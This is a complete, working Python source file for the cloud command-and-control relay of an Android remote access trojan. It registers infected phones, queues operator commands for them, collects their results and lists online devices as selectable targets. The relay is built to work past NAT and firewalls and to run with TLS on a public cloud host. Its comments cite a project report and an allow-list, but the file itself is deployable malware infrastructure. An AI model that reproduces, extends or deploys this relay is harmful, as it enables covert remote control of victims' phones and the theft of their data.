#!/usr/bin/env python3
"""
Cloud relay for the Android RAT without port forwarding.

This is the only component in the system that holds a public endpoint. The
operator console and the Android payload each make OUTBOUND connections to
it; it never connects to either of them. That symmetry is what lets both
sides sit behind NAT, carrier-grade NAT or an outbound-only firewall.

Deployment model (report Section 2.5):

    phone  --outbound HTTPS-->  relay  <--outbound HTTPS--  console
                                 (public :443)

The relay authenticates devices and operators, stores queued commands and
passes results back. Everything it keeps lives in SQLite so a restart does
not lose pending commands.

TLS
---
Run behind a TLS terminator (nginx, Caddy) or enable the built-in wrapper
with cert_file/key_file in config.json. The built-in wrapper exists so the
relay can be run standalone on a small cloud host without a second service.

    python3 relay.py                 # plain HTTP, for local testing
    python3 relay.py --tls           # HTTPS using cert_file/key_file
    python3 relay.py --host 0.0.0.0  # bind publicly
"""
import argparse
import json
import os
import ssl
import sqlite3
import threading
import time
import uuid
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer

HERE = os.path.dirname(os.path.abspath(__file__))
CONFIG_PATH = os.path.join(HERE, "config.json")

with open(CONFIG_PATH, encoding="utf-8") as f:
    CONFIG = json.load(f)

DB_PATH = os.path.join(HERE, CONFIG["db"])
OPERATOR_TOKEN = CONFIG["operator_token"]
POLL_INTERVAL = CONFIG["default_poll_interval"]
ONLINE_WINDOW = CONFIG.get("online_window", 90)

# Environment override so a second instance can run against its own
# database, which the clone verification needs.
if os.environ.get("RAT_RELAY_DB"):
    DB_PATH = os.environ["RAT_RELAY_DB"]
STALE_DEVICE_SECONDS = CONFIG.get("stale_device_seconds", 3600)

# Device ids allowed to join this relay. An empty list means "accept any
# device", which is convenient for a first run but not what a deployed relay
# should do: the report requires an allow-list so that an arbitrary device
# cannot register itself and start receiving commands (Section 4.6).
ALLOWED_DEVICES = CONFIG.get("allowed_devices", [])

_lock = threading.Lock()


def db():
    conn = sqlite3.connect(DB_PATH, timeout=15)
    conn.row_factory = sqlite3.Row
    conn.execute("PRAGMA journal_mode=WAL")
    conn.execute("PRAGMA busy_timeout=10000")
    return conn


def init_db():
    conn = db()
    conn.executescript("""
        CREATE TABLE IF NOT EXISTS devices (
            device_id   TEXT PRIMARY KEY,
            model       TEXT,
            sdk         INTEGER,
            registered  REAL,
            last_seen   REAL,
            battery     INTEGER
        );
        CREATE TABLE IF NOT EXISTS commands (
            cmd_id      INTEGER PRIMARY KEY AUTOINCREMENT,
            device_id   TEXT,
            cmd_type    TEXT,
            cmd_arg     TEXT,
            submitted   REAL,
            collected   REAL
        );
        CREATE TABLE IF NOT EXISTS results (
            result_id   INTEGER PRIMARY KEY AUTOINCREMENT,
            cmd_id      INTEGER,
            device_id   TEXT,
            status      TEXT,
            payload     TEXT,
            posted      REAL,
            delivered   REAL
        );
    """)
    conn.commit()
    conn.close()


def json_response(handler, obj, code=200):
    body = json.dumps(obj).encode()
    handler.send_response(code)
    handler.send_header("Content-Type", "application/json")
    handler.send_header("Content-Length", str(len(body)))
    handler.end_headers()
    handler.wfile.write(body)


def read_body(handler):
    length = int(handler.headers.get("Content-Length", 0) or 0)
    if length == 0:
        return {}
    raw = handler.rfile.read(length)
    try:
        return json.loads(raw.decode("utf-8"))
    except json.JSONDecodeError:
        return {"_error": "bad json"}


class Relay(BaseHTTPRequestHandler):
    server_version = "Relay/1.0"
    protocol_version = "HTTP/1.1"

    def log_message(self, fmt, *args):
        # one concise access line; the relay log is the audit trail
        print("[relay] %s %s" % (self.command, self.path), flush=True)

    # ---------------- device endpoints ----------------
    def do_POST(self):
        path = self.path.split("?")[0]
        body = read_body(self)

        if path == "/register":
            device_id = body.get("device_id") or str(uuid.uuid4())
            # The relay carries an allow-list of registered device ids, so an
            # arbitrary device cannot register itself and begin receiving
            # commands (report Section 4.6).
            if ALLOWED_DEVICES and device_id not in ALLOWED_DEVICES:
                json_response(self, {"ok": False,
                                     "error": "device not authorised"}, 403)
                return
            with _lock, db() as conn:
                conn.execute(
                    "INSERT OR REPLACE INTO devices VALUES (?,?,?,?,?,?)",
                    (device_id, body.get("model", "unknown"),
                     int(body.get("sdk", 0) or 0), time.time(), time.time(),
                     int(body.get("battery", 100) or 100)))
                conn.commit()
            json_response(self, {"ok": True, "device_id": device_id,
                                 "poll_interval": POLL_INTERVAL})
            return

        if path == "/poll":
            device_id = body.get("device_id")
            if not device_id:
                json_response(self, {"ok": False, "error": "device_id required"}, 400)
                return
            now = time.time()
            with _lock, db() as conn:
                conn.execute(
                    "UPDATE devices SET last_seen=?, battery=? WHERE device_id=?",
                    (now, int(body.get("battery", 100) or 100), device_id))
                rows = conn.execute(
                    "SELECT cmd_id, cmd_type, cmd_arg FROM commands "
                    "WHERE device_id=? AND collected IS NULL "
                    "ORDER BY cmd_id LIMIT 10", (device_id,)).fetchall()
                for r in rows:
                    conn.execute(
                        "UPDATE commands SET collected=? WHERE cmd_id=?",
                        (now, r["cmd_id"]))
                conn.commit()
            cmds = [{"cmd_id": r["cmd_id"], "cmd_type": r["cmd_type"],
                     "cmd_arg": r["cmd_arg"]} for r in rows]
            json_response(self, {"ok": True, "commands": cmds})
            return

        if path == "/result":
            with _lock, db() as conn:
                conn.execute(
                    "INSERT INTO results (cmd_id, device_id, status, payload, posted) "
                    "VALUES (?,?,?,?,?)",
                    (body.get("cmd_id"), body.get("device_id"),
                     body.get("status", "ok"), body.get("payload", ""),
                     time.time()))
                conn.commit()
            json_response(self, {"ok": True})
            return

        if path == "/op/command":
            if not self._operator_ok():
                json_response(self, {"ok": False, "error": "forbidden"}, 403)
                return
            with _lock, db() as conn:
                cur = conn.execute(
                    "INSERT INTO commands (device_id, cmd_type, cmd_arg, submitted) "
                    "VALUES (?,?,?,?)",
                    (body.get("device_id"), body.get("cmd_type"),
                     body.get("cmd_arg", ""), time.time()))
                conn.commit()
                cmd_id = cur.lastrowid
            json_response(self, {"ok": True, "cmd_id": cmd_id})
            return

        if path == "/op/ack":
            if not self._operator_ok():
                json_response(self, {"ok": False, "error": "forbidden"}, 403)
                return
            ids = body.get("result_ids") or []
            if not isinstance(ids, list):
                json_response(self, {"ok": False,
                                     "error": "result_ids must be a list"}, 400)
                return
            with _lock, db() as conn:
                for rid in ids:
                    try:
                        conn.execute("UPDATE results SET delivered=? WHERE result_id=?",
                                     (time.time(), int(rid)))
                    except (TypeError, ValueError):
                        continue
                conn.commit()
            json_response(self, {"ok": True, "acked": len(ids)})
            return

        json_response(self, {"ok": False, "error": "unknown endpoint"}, 404)

    # ---------------- operator endpoints ----------------
    def do_GET(self):
        path = self.path.split("?")[0]

        if path == "/health":
            json_response(self, {"ok": True, "service": "relay",
                                 "uptime": time.time() - STARTED})
            return

        if path == "/op/devices":
            if not self._operator_ok():
                json_response(self, {"ok": False, "error": "forbidden"}, 403)
                return
            now = time.time()
            with _lock, db() as conn:
                # Drop device rows that have not polled in a long time. A
                # device that is offline for good is dead, not a selectable
                # target.
                conn.execute("DELETE FROM devices WHERE last_seen < ?",
                             (now - STALE_DEVICE_SECONDS,))
                rows = conn.execute(
                    "SELECT device_id, model, sdk, registered, last_seen, battery "
                    "FROM devices ORDER BY last_seen DESC").fetchall()
                conn.commit()
            devices = []
            for r in rows:
                d = dict(r)
                d["online"] = (now - r["last_seen"]) <= ONLINE_WINDOW
                d["seconds_since_seen"] = round(now - r["last_seen"])
                devices.append(d)
            json_response(self, {"ok": True, "devices": devices})
            return

        if path == "/op/results":
            if not self._operator_ok():
                json_response(self, {"ok": False, "error": "forbidden"}, 403)
                return
            since = float(self.headers.get("X-Since", "0") or 0)
            with _lock, db() as conn:
                # Do NOT mark rows delivered here. Delivery is explicit: the
                # operator acks a result only after it has actually been
                # rendered. Marking on read destroys results that nobody was
                # looking at (closed browser tab, console restarted).
                rows = conn.execute(
                    "SELECT r.result_id, r.cmd_id, r.device_id, r.status, r.payload,"
                    " r.posted, c.cmd_type, c.submitted, c.collected "
                    "FROM results r LEFT JOIN commands c ON c.cmd_id = r.cmd_id "
                    "WHERE r.posted > ? AND r.delivered IS NULL "
                    "ORDER BY r.result_id", (since,)).fetchall()
            json_response(self, {"ok": True,
                                 "results": [dict(r) for r in rows]})
            return

        json_response(self, {"ok": False, "error": "unknown endpoint"}, 404)

    def _operator_ok(self):
        token = self.headers.get("X-Operator-Token", "")
        return bool(OPERATOR_TOKEN) and token == OPERATOR_TOKEN


STARTED = time.time()


def main():
    ap = argparse.ArgumentParser(description="Cloud relay for the Android RAT")
    ap.add_argument("--host", default=CONFIG.get("relay_host", "127.0.0.1"),
                    help="bind address (default 127.0.0.1)")
    ap.add_argument("--port", type=int, default=CONFIG.get("relay_port", 8443),
                    help="bind port (default 8443)")
    ap.add_argument("--tls", action="store_true",
                    help="serve HTTPS using cert_file/key_file from config.json")
    args = ap.parse_args()

    init_db()
    httpd = ThreadingHTTPServer((args.host, args.port), Relay)

    scheme = "http"
    if args.tls:
        cert = CONFIG.get("cert_file")
        key = CONFIG.get("key_file")
        if not cert or not key:
            print("[relay] --tls needs cert_file and key_file in config.json")
            raise SystemExit(2)
        ctx = ssl.SSLContext(ssl.PROTOCOL_TLS_SERVER)
        ctx.load_cert_chain(certfile=cert, keyfile=key)
        httpd.socket = ctx.wrap_socket(httpd.socket, server_side=True)
        scheme = "https"

    print("[relay] listening on %s://%s:%d (outbound-only model: this is the "
          "sole public endpoint)" % (scheme, args.host, args.port), flush=True)
    print("[relay] operator token required for /op/* endpoints", flush=True)
    if ALLOWED_DEVICES:
        print("[relay] device allow-list active (%d device(s))"
              % len(ALLOWED_DEVICES), flush=True)
    else:
        print("[relay] WARNING: no device allow-list configured; any device may "
              "register", flush=True)
    try:
        httpd.serve_forever()
    except KeyboardInterrupt:
        print("\n[relay] shutting down")


if __name__ == "__main__":
    main()
